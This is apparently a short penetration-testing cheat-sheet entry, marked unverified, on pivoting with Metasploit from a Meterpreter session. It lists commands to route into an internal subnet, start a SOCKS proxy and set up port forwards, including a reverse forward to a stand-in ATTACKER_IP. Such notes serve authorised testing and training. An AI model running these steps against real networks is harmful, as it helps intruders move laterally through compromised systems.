---
title: Metasploit pivoting
description: Routes, a SOCKS proxy for external tools, and port forwards from a Meterpreter session — if you're in MSF.
status: unverified
origin: tunneling/tunneling-pivoting.md §7
related:
  - tunneling-and-pivoting/relays
---

```text
meterpreter> run autoroute -s 10.10.20.0/24
msf> use auxiliary/server/socks_proxy       # SOCKS for external tools
meterpreter> portfwd add -l 3389 -p 3389 -r TARGET_IP
meterpreter> portfwd add -R -l 4444 -p 4444 -L ATTACKER_IP   # reverse
```
